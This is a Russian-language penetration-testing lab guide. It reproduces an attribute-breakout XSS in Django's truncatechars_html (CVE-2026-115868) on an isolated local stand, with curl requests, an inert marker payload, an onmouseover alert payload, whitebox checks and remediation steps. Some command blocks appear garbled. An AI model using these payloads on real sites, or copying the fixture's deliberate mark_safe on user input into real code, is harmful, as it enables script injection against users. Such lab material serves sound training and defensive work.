# LAB-12 — XSS через Django truncatechars_html (CVE-2026-115868)

## 1. Паспорт сценария

**Общая подготовка Kali, запуск изолированного overlay и тестовая сессия:** [KALI-QUICKSTART.md](KALI-QUICKSTART.md), разделы 1–4.

| Поле | Значение |
|---|---|
| ID | LAB-12 |
| Название | Django `truncatechars_html`: выход из HTML-атрибута при точном совпадении длины |
| Объект | Playlist Bridge, только ветка `broken`, vulnerable Compose overlay |
| CWE | CWE-79 — Improper Neutralization of Input During Web Page Generation (Cross-site Scripting) |
| CVE | CVE-2026-115868 — потенциальный XSS в `truncatechars_html` и `Truncator.chars(html=True)` |
| Затронутая версия стенда | Django 6.1.3 |
| Затронутые версии | Django 6.1 до 6.1.4; 6.0 до 6.0.11; 5.2 до 5.2.20. Неподдерживаемые старые ветки отдельно не оценивались |
| Исправленная версия | Django 6.1.4; для иных поддерживаемых веток — Django 6.0.11 и 5.2.20 либо более новые security releases |
| OWASP WSTG | WSTG v4.2: WSTG-INPV-01 — Testing for Reflected Cross Site Scripting |
| MITRE ATT&CK | Не назначается автоматически: факт attribute breakout не доказывает конкретную технику ATT&CK |
| CVSS | Upstream CVSS (CNA): 3.1 — 6.1 Medium (`CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N`); CVSS 4.0 — 5.1 Medium. Django policy severity: moderate. Локальный fixture требует reader-сессию, поэтому upstream PR:N нельзя автоматически переносить на оценку стенда |
| Тип | Blackbox input testing → HTML-context analysis → Whitebox dependency review |
| Безопасность | Только loopback/host-only стенд, фиктивная reader-сессия, синтетический маркер; CI не исполняет JavaScript |

**Граница доказательства:** CVE затрагивает конкретный граничный случай в двух API: template filter `truncatechars_html` и `Truncator.chars(html=True)`. Текстовая часть, длина которой точно совпадает с лимитом усечения, может быть добавлена без HTML-экранирования. Условие воспроизведения — результат соответствующего API сохраняет статус `SafeString` и затем выводится в HTML-атрибут. LAB-12 моделирует уже очищенный текстовый HTML-фрагмент как `SafeString`; символы `<` и `>` отклоняются, поэтому fixture проверяет именно выход кавычки из атрибута, а не произвольную вставку HTML. Автоматический DAST использует безвредный `data-lab-xss` атрибут и подтверждает выход из контекста атрибута; он не запускает JavaScript и не доказывает кражу cookie или данных.

## 2. Цель и гипотеза

Цель — определить, может ли пользовательское значение, обработанное Django `truncatechars_html`, выйти из HTML-атрибута при точном совпадении длины текста и лимита.

- H1: runtime использует затронутую Django 6.1.3.
- H2: `truncatechars_html` получает контролируемое значение как `SafeString`, представляющий предварительно очищенный текстовый HTML-фрагмент.
- H3: длина текстовой части точно равна лимиту.
- H4: результат выводится в HTML-атрибут как безопасный HTML.
- H5: кавычка из значения становится границей нового атрибута.

Наличие только уязвимой версии не подтверждает H2–H5. Для положительного результата нужны HTTP-ответ с новым атрибутом и Whitebox-сопоставление фильтра с HTML-контекстом.

## 3. Предусловия и тестовые данные

1. Стенд запущен через `compose.yaml` + `compose.vulnerable.yaml`, порт 8001 доступен только на loopback/host-only.
2. Django установлен из `requirements-vulnerable.txt`; ожидаемая версия — 6.1.3.
3. Создана синтетическая учётная запись `lab_dast_reader`; её cookie jar подготовлен по KALI-QUICKSTART.
4. В запросах используется только фиксированный маркер длиной 18 символов:

```text
x" data-lab-xss="1
```

Длина маркера — 18 символов. Параметр `limit=18` намеренно создаёт граничное условие CVE. В fixture текст передаётся фильтру как `SafeString`, чтобы результат сохранил safe-контекст при выводе в шаблон. Символы `<` и `>` отклоняются: fixture не принимает произвольную HTML-разметку. Маркер не содержит исполняемого JavaScript.

## 4. Инструменты

| Инструмент | Назначение |
|---|---|
| curl | Получение страницы, передача точного payload и сохранение ответа |
| grep | Проверка фактического HTML-фрагмента и версии Django |
| ffuf + SecLists | Ограниченный discovery уже обнаруженных путей, если маршрут не найден при обходе |
| WhatWeb / Nmap | Общий fingerprint и проверка локального HTTP-сервиса по процедуре KALI-QUICKSTART |
| Браузер Kali + DevTools | Проверка DOM-структуры и контекста атрибутов; JavaScript PoC — только локально |
| pip / Django shell | Whitebox-проверка версии и исправления |

Burp Suite (необязательно) и OWASP ZAP (необязательно) могут использоваться как дополнительные средства.

## 5. Blackbox-разведка и подтверждение гипотезы

### 5.1 Найдите точку ввода и тип ответа

Откройте приложение в отдельном профиле браузера Kali под тестовой учётной записью. Просмотрите страницу и Network history, чтобы определить, какие ответы содержат пользовательские preview/summary. Затем проверьте доступность страницы LAB-12:

```bash
export LAB_BASE='http://127.0.0.1:8001'
curl -sS -i --cookie reader.cookies \
  "$LAB_BASE/_lab/cve/django-truncatechars-html/"
```

Параметры:
- `-sS` отключает progress meter, но сохраняет сообщения об ошибках;
- `-i` включает HTTP status и headers;
- `--cookie reader.cookies` использует отдельную аутентифицированную сессию reader.

Ожидается HTTP 200 и HTML-страница. Если ответ перенаправляет на login, проверьте cookie jar и авторизацию; не считайте редирект подтверждением XSS.

### 5.2 Передайте точный граничный payload

```bash
curl -sS --get --cookie reader.cookies \
  --data-urlencode 'text=x" data-lab-xss="1' \
  --data-urlencode 'limit=18' \
  "$LAB_BASE/_lab/cve/django-truncatechars-html/" \
  -o lab12-response.html

grep -F '<div id="lab-preview" data-preview="x" data-lab-xss="1">' lab12-response.html
grep -F 'data-django-version="6.1.3"' lab12-response.html
```

Разбор:
- `--get` помещает параметры в query string;
- `--data-urlencode` кодирует кавычки и пробелы, не меняя логическое значение;
- `-o` сохраняет HTTP body в файл для анализа;
- `grep -F` ищет буквальную строку, а не регулярное выражение.

**Ожидаемое поведение уязвимой версии:** значение после обработки содержит соседний атрибут `data-lab-xss="1"`. Исходная кавычка из пользовательского текста закрыла `data-preview`. В body также указана версия Django 6.1.3.

**Отрицательный контроль:** обычный текст не должен создавать дополнительный атрибут:

```bash
curl -sS --get --cookie reader.cookies \
  --data-urlencode 'text=ordinary-preview' \
  --data-urlencode 'limit=18' \
  "$LAB_BASE/_lab/cve/django-truncatechars-html/" \
  -o lab12-control.html

grep -F '<div id="lab-preview" data-preview="ordinary-preview">' lab12-control.html
if grep -Fq 'data-lab-xss="1"' lab12-control.html; then
  echo 'Unexpected marker in negative control' >&2
  exit 1
fi
```

Отсутствие маркера в отрицательном контроле и его появление только в граничном запросе помогает исключить ложное срабатывание из-за статической разметки шаблона.

### 5.2b Проверьте второй API Django — Truncator.chars(html=True)

Официальное описание CVE включает не только template filter, но и публичный метод `django.utils.text.Truncator.chars()` с `html=True`. Повторите тот же тест, явно выбрав `method=truncator`:

```bash
curl -sS --get --cookie reader.cookies \\
  --data-urlencode 'text=x" data-lab-xss="1' \\
  --data-urlencode 'limit=18' \\
  --data-urlencode 'method=truncator' \\
  "$LAB_BASE/_lab/cve/django-truncatechars-html/" \\
  -o lab12-truncator-response.html

grep -F '<div id="lab-preview" data-preview="x" data-lab-xss="1">' lab12-truncator-response.html
grep -F 'data-django-version="6.1.3"' lab12-truncator-response.html
```

Параметр `method=truncator` вызывает `Truncator(value).chars(limit, html=True)`; шаблон выводит результат метода напрямую в атрибут и не применяет второй фильтр. Ожидается тот же инертный sibling-атрибут. Для отрицательного контроля используйте `text=ordinary-preview` и ожидайте отсутствие `data-lab-xss`.

### 5.3 Проверка DOM и безопасная демонстрация XSS-контекста

Откройте URL с теми же параметрами в браузере Kali. В DevTools → Elements проверьте элемент `#lab-preview`: в уязвимом ответе `data-lab-xss` должен отображаться отдельным атрибутом, а не частью значения `data-preview`.

Для ручной демонстрации потенциального выполнения JavaScript разрешён только локальный стенд и отдельная reader-сессия. Используйте короткий обработчик события:

```text
x" onmouseover="alert(1)
```

Его длина — 24 символа; передайте `limit=24`. После загрузки страницы наведите указатель на preview. Если браузер показывает alert, зафиксируйте факт выполнения в контексте origin стенда. Не переносите payload на внешние сайты и не добавляйте код для чтения/отправки cookie, токенов или содержимого других страниц.

Если автоматический HTTP-маркер сработал, а браузерная проверка не выполнялась, результат формулируется как подтверждённый HTML-attribute breakout / потенциальный XSS, но не как доказанное выполнение JavaScript.

## 6. Whitebox-анализ

1. Проверьте версию в контейнере:

```bash
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c 'import django; print(django.get_version())'
```

2. Проверьте использование фильтра и контекст шаблона:

```bash
grep -n -A35 -B5 'def insecure_django_truncatechars_html' transfer/vulnerable_views.py
grep -n 'mark_safe' transfer/vulnerable_views.py
grep -n 'truncatechars_html' transfer/templates/transfer/lab12_django_truncatechars_html.html
grep -n 'Truncator(value).chars(limit, html=True)' transfer/vulnerable_views.py
grep -n 'data-preview' transfer/templates/transfer/lab12_django_truncatechars_html.html
grep -n 'Django==6.1.3' requirements-vulnerable.txt
```

3. Обратите внимание на `mark_safe(value)` в view и `truncatechars_html` в шаблоне: это воспроизводит штатный путь Django template filter. Фильтр помечен `is_safe=True`, поэтому safe-вход сохраняет статус safe при выводе. В реальном приложении нельзя применять `mark_safe` к произвольному пользовательскому вводу; здесь вход ограничен текстом без угловых скобок, чтобы изолировать CVE-предусловие.
4. Сопоставьте поведение с официальным исправлением: Django изменил финальную ветку `Truncator.chars()`, чтобы экранировать chunk, который точно заполняет оставшуюся длину. Исправление для ветки Django 6.1 вошло в 6.1.4. В данном стенде намеренно закреплена версия 6.1.3 только в vulnerable overlay.

## 7. Влияние и классификация

- **CWE-79:** недостаточная нейтрализация пользовательского ввода при формировании HTML.
- **CVE-2026-115868:** уязвимость Django `truncatechars_html` / `Truncator.chars(html=True)` при точном совпадении длины и выводе в HTML-атрибут.
- **Конфиденциальность:** потенциальный доступ к данным, отображаемым в origin приложения, зависит от реального браузерного контекста и ограничений cookie.
- **Целостность:** потенциальное выполнение JavaScript от имени origin при достижении уязвимого HTML-контекста.
- **Доступность:** в рамках данного PoC не проверяется.
- **Границы:** fixture ограничивает ввод текстом без `<`/`>` и передаёт его как `SafeString`, моделируя предварительно очищенный HTML-фрагмент. CI доказывает HTTP attribute breakout инертным маркером. Браузерный alert, кража сессии и эксфильтрация не заявляются без отдельного ручного доказательства.

## 8. Рекомендации по устранению

Обновите Django до 6.1.4 или более новой поддерживаемой security-версии; для веток 6.0 и 5.2 используйте исправленные patch releases 6.0.11 и 5.2.20 соответственно либо более новые security releases. Не закрепляйте уязвимую версию в production manifest. В приложении не выводите пользовательский результат `truncatechars_html` в HTML-атрибуты: используйте обычное текстовое содержимое с автоэкранированием либо отдельную строгую схему атрибутов. Не применяйте `mark_safe` к недоверенному тексту. Сохраняйте регрессионный тест на точную длину и проверяйте как граничный ввод, так и обычный preview.

Для временного retest на локальном vulnerable overlay обновите только Django в контейнере до исправленной версии:

```bash
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web \
  python -m pip install --no-deps 'Django==6.1.4'
docker compose -f compose.yaml -f compose.vulnerable.yaml restart web
```

После перезапуска повторите запрос из раздела 5.2. Ожидается, что кавычки в значении будут представлены как `&quot;`, а `data-lab-xss` больше не будет отдельным DOM-атрибутом. Затем проверьте штатный preview и обычные страницы приложения. Для возврата к воспроизводимому уязвимому состоянию пересоздайте overlay с build:

```bash
docker compose -f compose.yaml -f compose.vulnerable.yaml down
docker compose -f compose.yaml -f compose.vulnerable.yaml up -d --build
```

Эта операция пересоздаёт лабораторное окружение; используйте только отдельную тестовую базу и synthetic data.

## 9. Ретест и критерии закрытия

- [ ] На Django 6.1.3 точный 18-символьный маркер создаёт дополнительный HTML-атрибут через template filter.
- [ ] Тот же маркер создаёт дополнительный HTML-атрибут через `Truncator.chars(html=True)`.
- [ ] Обычный текст не создаёт дополнительный атрибут в обоих режимах.
- [ ] В браузере проверено, является ли результат исполняемым XSS в фактическом DOM-контексте; если проверка не проводилась, это явно указано.
- [ ] После обновления до Django 6.1.4 кавычки экранируются, отдельный атрибут отсутствует.
- [ ] Обычный preview продолжает отображаться штатно.
- [ ] Зафиксированы версии Django, commit стенда, запросы/ответы и SHA-256 обезличенных доказательств.

Закрытие LAB допускается только после фактического исправленного retest. Успешный CI на уязвимой версии подтверждает воспроизводимость дефекта, а не его устранение.

## 10. Паспорт тест-кейса

| Поле | Значение |
|---|---|
| ID | TC-LAB-12-01 |
| CWE / CVE | CWE-79 / CVE-2026-115868 |
| Объект | `/_lab/cve/django-truncatechars-html/` |
| Метод | GET |
| Роль | Аутентифицированный синтетический reader |
| Предусловия | Django 6.1.3; text length = limit; вывод результата `truncatechars_html` или `Truncator.chars(html=True)` в HTML-атрибут |
| CVSS | Upstream CVSS: 6.1 (3.1), 5.1 (4.0); локальный fixture отдельно не пересчитывался, поскольку требует reader-сессию |
| Инструменты | Kali Linux, curl, grep, браузер DevTools, Django shell |
| Положительное доказательство | HTTP 200 и отдельный `data-lab-xss="1"` через оба API: template filter и `Truncator.chars(html=True)` |
| Отрицательный контроль | Обычный текст без дополнительного атрибута для обоих API |
| Фактический результат CI | Run #2681: 937 tests passed, 167 subtests passed; targeted Kali LAB DAST produced 10 findings. LAB-12 positive HTTP 200 and ordinary-text control HTTP 200. Artifact: `broken-lab-dast-evidence.zip`; CI uses inert marker only |
| Исправление | Django 6.1.4+ и отказ от вывода недоверенного safe HTML в атрибуты |
| Retest | Экранированные кавычки, отсутствие соседнего атрибута, штатный preview |
| Статус | Unit tests и targeted Kali DAST подтверждены в run #2681. Full authenticated OWASP ZAP завершился успешно: 119 PASS, 0 FAIL, 0 WARN, 1 INFO; ZAP SARIF содержит 0 findings. Ручной browser PoC и retest на исправленной версии на момент этого run не проводились; для patched retest добавлена отдельная CI-проверка `lab12-patched-regression` на Django 6.1.4. |


## 11. Источники

- [Django security release от 2 декабря 2026 года: CVE-2026-115868](https://www.djangoproject.com/weblog/2026/dec/02/security-releases/) — описание затронутого фильтра, условия XSS, severity moderate и исправленные patch releases.
- [CVE record CVE-2026-115868](https://www.cve.org/CVERecord?id=CVE-2026-115868) — CNA CVSS metrics: 6.1 (CVSS 3.1) и 5.1 (CVSS 4.0); vector и оценка относятся к upstream CVE, а не к локальному reader-only fixture.
- [Официальный patch Django 6.1 для CVE-2026-115868](https://github.com/django/django/commit/7cf220a2486a7c5944893818bad9a6bbaebc48df) — экранирование финального text chunk и регрессионный тест.

## Приложение A — разбор команд

Все команды ниже выполняются в терминале Kali после подготовки отдельной reader-сессии по KALI-QUICKSTART. Команды не обращаются к внешним адресам.

```bash
curl -sS --get --cookie reader.cookies \
  --data-urlencode 'text=x" data-lab-xss="1' \
  --data-urlencode 'limit=18' \
  "$LAB_BASE/_lab/cve/django-truncatechars-html/" \
  -o lab12-response.html
grep -F '<div id="lab-preview" data-preview="x" data-lab-xss="1">' lab12-response.html
grep -F 'data-django-version="6.1.3"' lab12-response.html
```

`curl` отправляет аутентифицированный GET и сохраняет только тело ответа; `grep -F` проверяет точный HTML-маркер и версию зависимости. Ненулевой код возврата grep означает, что ожидаемый фрагмент не найден и положительный результат не подтверждён.

```bash
curl -sS --get --cookie reader.cookies \\
  --data-urlencode 'text=x" data-lab-xss="1' \\
  --data-urlencode 'limit=18' \\
  --data-urlencode 'method=truncator' \\
  "$LAB_BASE/_lab/cve/django-truncatechars-html/" \\
  -o lab12-truncator-response.html
grep -F '<div id="lab-preview" data-preview="x" data-lab-xss="1">' lab12-truncator-response.html
```

Для второго запроса `method=truncator` переключает fixture на `Truncator.chars(html=True)`; `-o` сохраняет ответ отдельно, а `grep -F` ищет буквальный sibling-атрибут. В паре с первым запросом это подтверждает обе API-поверхности, указанные в upstream advisory.


## Приложение B. CLI-разведка preview-функции и граничный XSS PoC

```bash
export LAB_HOST='127.0.0.1'
export LAB_BASE="http://$LAB_HOST:8001"
nmap -n -Pn -sT -sV -p 8001 "$LAB_HOST"
whatweb -a 1 "$LAB_BASE/"
curl -sS "$LAB_BASE/" -o lab12-index.html
grep -Ein 'preview|truncate|description|comment|title|search' lab12-index.html
Run the version check in PowerShell on the Docker host, from the repository root (not in the separate Kali VM):

```powershell
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import django; print('Django:', django.get_version())"
```

This reports the dependency version used by the target container, not the Kali host.
curl -sS --get --cookie reader.cookies \
  --data-urlencode 'text=x" data-lab-xss="1' \
  --data-urlencode 'limit=18' \
  "$LAB_BASE/_lab/cve/django-truncatechars-html/" -o lab12-filter.html
grep -F '<div id="lab-preview" data-preview="x" data-lab-xss="1">' lab12-filter.html
curl -sS --get --cookie reader.cookies \
  --data-urlencode 'text=x" data-lab-xss="1' \
  --data-urlencode 'limit=18' \
  --data-urlencode 'method=truncator' \
  "$LAB_BASE/_lab/cve/django-truncatechars-html/" -o lab12-truncator.html
grep -F '<div id="lab-preview" data-preview="x" data-lab-xss="1">' lab12-truncator.html
```

Nmap/WhatWeb выполняют fingerprint; `grep` ищет пользовательские preview-поверхности. Внешнее обнаружение маршрута должно опираться на фактическую навигацию/HTTP history; специальный `/_lab/` endpoint изолирует upstream Django API и не доказывает, что штатная бизнес-функция использует этот путь. Версия Django читается внутри контейнера `web`, а не в Kali. `curl --get --cookie` отправляет аутентифицированный GET; `--data-urlencode` кодирует граничный ввод; `-o` сохраняет HTML.

Оба режима должны сформировать отдельный атрибут `data-lab-xss="1"` на уязвимой версии. Это инертный DOM marker, не выполнение JavaScript. Для browser-level проверки откройте ответ только в локальном тестовом контексте и проверьте DOM в DevTools. Важно: `Truncator.chars(html=True)` возвращает обычную строку; fixture отдельно применяет `mark_safe`, моделируя доверие вызывающего к HTML-aware результату. Не утверждайте, что сам метод возвращает SafeString. Retest на исправленной поддерживаемой Django security-версии: кавычка экранируется, sibling-атрибут отсутствует в обоих режимах, штатный preview продолжает отображаться.
